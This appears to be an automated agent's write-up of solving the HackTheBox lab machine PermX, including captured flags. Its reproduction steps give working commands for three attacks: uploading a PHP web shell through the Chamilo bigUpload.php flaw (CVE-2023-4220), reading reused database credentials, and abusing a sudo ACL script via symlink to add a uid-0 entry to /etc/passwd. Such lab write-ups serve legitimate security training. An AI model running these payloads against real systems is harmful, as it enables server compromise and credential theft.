# PermX (HTB machine 613)

- **Difficulty** 34 (Easy), Linux
- **Started** 2026-11-26T15:00:33Z, IP `10.129.137.176`
- **ArTeX task** 46
- **User flag** `869fed918c34af905ab874ae0f96dec4` — accepted
- **Root flag** `fafdfc8b57c5b05d53568ac1bf6f4277` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 75 blobs referencing `10.129.137.176`.
- ArTeX task `46`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Unauthenticated file upload in Chamilo bigUpload.php on lms.permx.htb leads to remote code execution as www-data (finding #89, `unrestricted_file_upload (CVE-2023-4220)`)
  - **high** — User mtz can run /opt/acl.sh via NOPASSWD sudo; symlink to /etc/passwd grants mtz rwx on the file, allowing a uid-0 account and root compromise (finding #90, `sudo_misconfiguration / symlink ACL abuse (privilege escalation)`)
  - **high** — Chamilo configuration.php exposes DB password that is reused as system user mtz's password, giving SSH access and user.txt (finding #91, `credential_exposure / password reuse`)

## Evidence-backed expansion

### Enumeration

- Host / asset: 10.129.137.176 — vhost lms.permx.htb (Apache/2.4.52 on Ubuntu) (finding #89)
- Product: Chamilo LMS (<meta name="generator" content="Chamilo 1">, title PermX - LMS - Portal) (finding #89)
- Vulnerable endpoint: POST /main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported (finding #89)
- Parameter: multipart field bigUploadFile (+ attacker-controlled filename) (finding #89)
- Write location: /main/inc/lib/javascript/bigupload/files/ (and files/thumbnails/ for the same component) (finding #89)
- Auth required: none (finding #89)
- Related endpoints observed: /main/inc/lib/javascript/bigupload/files/ → HTTP 200, directory listing; /main/install/ → HTTP 200 (installer reachable) (finding #89)
- Asset: permx / 10.129.137.176 (assets 513, 527), Linux, SSH (22) and HTTP (80, Chamilo LMS vhosts). (finding #90)
- Interface: local sudo rule (ALL : ALL) NOPASSWD: /opt/acl.sh for the user mtz; the script itself (/opt/acl.sh) and its use of setfacl as root. (finding #90)
- Parameter: the file/target argument (3rd positional) of acl.sh, plus attacker-chosen user/perm. (finding #90)
- Writable target reached: /etc/passwd (any root-owned file reachable through a /home/mtz/*-prefixed symlink). (finding #90)
- Scope of this report: this single finding (root cause = acl.sh symlink/path-validation flaw). The Chamilo upload RCE (finding 608) and the credential exposure (finding 610) that delivered mtz's credentials are separate findings. (finding #90)
- Asset: 10.129.137.176 (Host lms.permx.htb), Chamilo LMS 1.11.x tree under /var/www/chamilo. (finding #91)
- Sensitive file: /var/www/chamilo/app/config/configuration.php ($_configuration['db_user'], $_configuration['db_password']). (finding #91)
- Credential exposed: mtz : <password omitted>, valid on TCP/22 (OpenSSH). (finding #91)
- Also exposed in the same file: db_host = localhost, db_user = chamilo (relevance to MySQL access unverified). (finding #91)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #89 (critical, `unrestricted_file_upload (CVE-2023-4220)`) — Unauthenticated file upload in Chamilo bigUpload.php on lms.permx.htb leads to remote code execution as www-data**
- **Enumeration / affected scope:** (1) Host / asset: 10.129.137.176 — vhost lms.permx.htb (Apache/2.4.52 on Ubuntu) (2) Product: Chamilo LMS (<meta name="generator" content="Chamilo 1">, title PermX - LMS - Portal) (3) Vulnerable endpoint: POST /main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported (4) Parameter: multipart field bigUploadFile (+ attacker-controlled filename) (5) Write location: /main/inc/lib/javascript/bigupload/files/ (and files/thumbnails/ for the same component) (6) Auth required: none (7) Related endpoints observed: /main/inc/lib/javascript/bigupload/files/ → HTTP 200, directory listing; /main/install/ → HTTP 200 (installer reachable)
- **Attack path:** The Chamilo LMS instance served as lms.permx.htb on 10.129.137.176 exposes the legacy bigUpload.php AJAX upload handler at /main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported, which accepts file uploads without any session/authentication check and writes them into a web-served directory (/main/inc/lib/javascript/bigupload/files/) using the client-supplied filename. Uploading a .php file therefore yields unauthenticated remote code execution as the web server user www-data (CVE-2023-4220 class).
- **Key reproduction steps:** (1) Resolve the vhost (no DNS on the box, so pin it locally): echo "10.129.137.176 permx.htb lms.permx.htb www.permx.htb" >> /etc/hosts (2) Confirm the upload handler is reachable and unauthenticated: curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' -H 'Host: lms.permx.htb' 'http://10.129.137.176/main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported' → 200 (3) Build a minimal PHP web shell: printf '<?php system($_GET["c"]); ?>' > sh.php (4) Upload it with no cookies or credentials at all: curl --noproxy '*' -s -H 'Host: lms.permx.htb' -F 'bigUploadFile=@sh.php;filename=sh.php' 'http://10.129.137.176/main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported' → The file has successfully been uploaded. (5) Execute commands through the uploaded file: curl --noproxy '*' -s -H 'Host: lms.permx.htb' 'http://10.129.137.176/main/inc/lib/javascript/bigupload/files/sh.php?c=id' → uid=33(www-data) gid=33(www-data) groups=33(www-data) (6) Confirm the write directory is web-listed (proves the shell path and that arbitrary filenames persist): curl --noproxy '*' -s -H 'Host: lms.permx.htb' 'http://10.129.137.176/main/inc/lib/javascript/bigupload/files/' (7) Optional validation of real impact — read the app config through the shell: curl --noproxy '*' -s -G -H 'Host: lms.permx.htb' --data-urlencode 'c=grep -iE "db_user | db_password | db_host" /var/www/chamilo/app/config/configuration.php' 'http://10.129.137.176/main/inc/lib/javascript/bigupload/files/sh.php'
- **Outcome / measured impact:** 1 of 1 upload attempts succeeded without a session cookie (HTTP 200, body The file has successfully been uploaded.), i.e. the endpoint has zero authentication enforcement. 4 of 4 command payloads sent through the uploaded shell executed and returned output (id, configuration-file grep, /home + /etc/passwd listing, and a combined sshd_config/crontab/cron.d/su enumeration) — a 100% success rate, not a single error/timing signal. Executed as uid=33(www-data) gid=33(www-data) groups=33(www-data) (confirmed by id). Secrets reachable from the shell: 2 lines of DB configuration (db_user, db_password) plus db_host — i.e. all credentials the app uses for its database. Proof basis: executed live against 10.129.137.176 during work #604 (evidence step ids 21098, 21103, 21104, 21159). No HTTP traffic was auto-bound to this finding (agent traffic binding was disabled for this run, version 0, empty binding list), so the evidence below is quoted from the recorded command output rather than from a bound request/response pair.

**Finding #90 (high, `sudo_misconfiguration / symlink ACL abuse (privilege escalation)`) — User mtz can run /opt/acl.sh via NOPASSWD sudo; symlink to /etc/passwd grants mtz rwx on the file, allowing a uid-0 account and root compromise**
- **Enumeration / affected scope:** (1) Asset: permx / 10.129.137.176 (assets 513, 527), Linux, SSH (22) and HTTP (80, Chamilo LMS vhosts). (2) Interface: local sudo rule (ALL : ALL) NOPASSWD: /opt/acl.sh for the user mtz; the script itself (/opt/acl.sh) and its use of setfacl as root. (3) Parameter: the file/target argument (3rd positional) of acl.sh, plus attacker-chosen user/perm. (4) Writable target reached: /etc/passwd (any root-owned file reachable through a /home/mtz/*-prefixed symlink). (5) Scope of this report: this single finding (root cause = acl.sh symlink/path-validation flaw). The Chamilo upload RCE (finding 608) and the credential exposure (finding 610) that delivered mtz's credentials are separate findings.
- **Attack path:** User mtz on the HTB host permx (10.129.137.176) is allowed to run /opt/acl.sh as root through a NOPASSWD sudoers rule. The script only checks that the supplied path starts with /home/mtz/ and passes a shell [ -f ] test, then runs setfacl as root. A symlink in /home/mtz/ satisfies both checks while the ACL is applied to the *resolved* target, so mtz obtained rwx on /etc/passwd, edited the passwd database, and executed commands as uid=0(root), reading /root/root.txt.
- **Key reproduction steps:** (1) Confirm the sudo grant: ssh mtz@10.129.137.176 # then: id; sudo -l (2) Read the helper script to identify the validation weakness: (3) Point a /home/mtz/-prefixed symlink at the passwd database and let root run setfacl on it: sudo /opt/acl.sh mtz rwx /home/mtz/pp # RC=0 getfacl /etc/passwd # -> user:mtz:rwx mask::rwx (4) Abuse the write grant to add a uid-0 account (and/or promote mtz to uid 0): echo 'pwnx:<hash omitted> >> /etc/passwd grep -vE '^(TEST | pwnx:)' /etc/passwd | sed 's/^mtz:x:1000:1000:/mtz:x:0:0:/' > /home/mtz/pw5 cat /home/mtz/pw5 > /etc/passwd grep -E '^mtz:' /etc/passwd # -> mtz:x:0:0:mtz:/home/mtz:/bin/bash (5) SSH password login as a uid-0 identity is refused by PermitRootLogin prohibit-password (SSH treats uid 0 as root), so obtain the root shell through a real TTY: su requires a pty. # executed on the target (here via the CVE-2023-4220 sh.php webshell) import pty, os, time pid, fd = pty.fork() if pid == 0: os.execv("/bin/su", ["su", "mtz", "-c", "id; cat /root/root.txt 2>&1"]) time.sleep(0.5) os.write(fd, b"<password omitted>\n") out = b"" while True: try: d = os.read(fd, 4096) except OSError: break if not d: break out += d print(out.decode(errors="replace")) (6) (Cleanup performed) restore mtz to 1000:1000 and drop the pwnx line, then verify with id mtz.
- **Outcome / measured impact:** 1 of 1 symlink target tested bypassed the path validation (/home/mtz/pp → /etc/passwd), RC=0 from sudo /opt/acl.sh mtz rwx /home/mtz/pp. getfacl /etc/passwd returned user:mtz:rwx with mask::rwx — a write grant on the root-owned passwd database, confirmed live. Attacker outcome reached end-to-end: uid=0(root) gid=0(root) and root.txt = <hex omitted> (1 of 1 root-only file read). Two separate passwd manipulations were performed: a new uid-0 account pwnx appended (confirmed in the file tail), and mtz's own entry rewritten to mtz:x:0:0:... (confirmed by grep '^mtz:' /etc/passwd). Both were reverted afterwards (mtz back to 1000:1000, pwnx removed) — restoration verified with id mtz → uid=1000(mtz). Basis: executed live against 10.129.137.176. One earlier passwd rewrite attempt returned bash: line 1: /etc/passwd: <redacted> denied (step 21136) while the next attempt in the same style succeeded (step 21147); the transient cause was not investigated and is unverified — it did not block the exploit. Not measured / untested: escalation of the same primitive onto /etc/sudoers (a symlink /home/mtz/s → /etc/sudoers and acl.sh mtz rwx was attempted, but the follow-up SSH session failed for an unrelated reason, so that path is unconfirmed).

**Finding #91 (high, `credential_exposure / password reuse`) — Chamilo configuration.php exposes DB password that is reused as system user mtz's password, giving SSH access and user.txt**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.176 (Host lms.permx.htb), Chamilo LMS 1.11.x tree under /var/www/chamilo. (2) Sensitive file: /var/www/chamilo/app/config/configuration.php ($_configuration['db_user'], $_configuration['db_password']). (3) Credential exposed: mtz : <password omitted>, valid on TCP/22 (OpenSSH). (4) Also exposed in the same file: db_host = localhost, db_user = chamilo (relevance to MySQL access unverified).
- **Attack path:** The Chamilo LMS installation on lms.permx.htb stores the MySQL credentials in plaintext in /var/www/chamilo/app/config/configuration.php. The DB password <password omitted> is reused as the operating-system account password for local user mtz (uid 1000), so a web-tier file read becomes a full interactive SSH shell as a non-privileged system user.
- **Key reproduction steps:** (1) Add the vhost to the local resolver: echo "10.129.137.176 permx.htb lms.permx.htb www.permx.htb" >> /etc/hosts. (2) Confirm the web shell on the LMS vhost (uses the bigUpload flaw, finding #89). Locally the payload sh.php was uploaded with: curl --noproxy '*' -H 'Host: lms.permx.htb' -F 'bigUploadFile=@sh.php;filename=sh.php' 'http://10.129.137.176/main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported' → response The file has successfully been uploaded. (HTTP 200); sh.php returns uid=33(www-data). (3) Read the credential out of the application config through the shell: curl --noproxy '*' -H 'Host: lms.permx.htb' 'http://10.129.137.176/main/inc/lib/javascript/bigupload/files/sh.php?c=grep%20-iE%20"db_user%7Cdb_password%7Cdb_name%7Cdb_host" /var/www/chamilo/app/config/configuration.php' (4) Reuse the leaked password over SSH (the container has no ssh binary, so paramiko was used): python3 sshcmd.py mtz '<password omitted>' 'id; cat ~/user.txt' (5) Successful login returns uid=1000(mtz) and the flag <hex omitted>.
- **Outcome / measured impact:** 1 of 1 credential pairs tested authenticated: mtz@10.129.137.176 with <password omitted> → uid=1000(mtz) gid=1000(mtz) groups=1000(mtz). 1 confidential file read over SSH: ~/user.txt → <hex omitted>. The config file disclosed 3 plaintext-sensitive values in one request (db_host, db_user, db_password); the same password was reused for the system account (1 of 1 reuse attempt successful). Not measured: whether the same password also authenticates the MySQL user chamilo over localhost (the DB is bound to localhost and was not probed); whether other system accounts reuse it (only mtz was tested). Both are marked unverified. Basis: executed live against the target.

### Privilege escalation

- **Finding #90 (high) — User mtz can run /opt/acl.sh via NOPASSWD sudo; symlink to /etc/passwd grants mtz rwx on the file, allowing a uid-0 account and root compromise:** User mtz on the HTB host permx (10.129.137.176) is allowed to run /opt/acl.sh as root through a NOPASSWD sudoers rule. The script only checks that the supplied path starts with /home/mtz/ and passes a shell [ -f ] test, then runs setfacl as root. A symlink in /home/mtz/ satisfies both checks while the ACL is applied to the *resolved* target, so mtz obtained rwx on /etc/passwd, edited the passwd database, and executed commands as uid=0(root), reading /root/root.txt.
- **Finding #91 (high) — Chamilo configuration.php exposes DB password that is reused as system user mtz's password, giving SSH access and user.txt:** The Chamilo LMS installation on lms.permx.htb stores the MySQL credentials in plaintext in /var/www/chamilo/app/config/configuration.php. The DB password <password omitted> is reused as the operating-system account password for local user mtz (uid 1000), so a web-tier file read becomes a full interactive SSH shell as a non-privileged system user.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 613).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=46` has status `done`, completed `2026-11-26T15:06:22.723608+00:00`.
- Findings recorded for this task: 3 (finding IDs #89, #90, #91).

### Source references

- Queue entry: `notes/queue.json` (id 613, slug `permx-613`, state `solved`, retired `true`).
- Task record: `data/tasks/46/` (8 files; task name `HTB PermX (10.129.137.176)`).
- Local ARTEX task DB findings: #89, #90, #91.
- Captured transcripts: `data/transcripts/conv-90.jsonl`, `data/transcripts/conv-91.jsonl`, `data/transcripts/conv-92.jsonl`, `data/transcripts/exp46-planner.jsonl`, `data/transcripts/exp46-worker-i604.jsonl`, `data/transcripts/exp46-worker-i611.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 75 blobs referencing `10.129.137.176`.
- Historical ARTEX run log: `.work/logs/box-613.log` (main checkout).
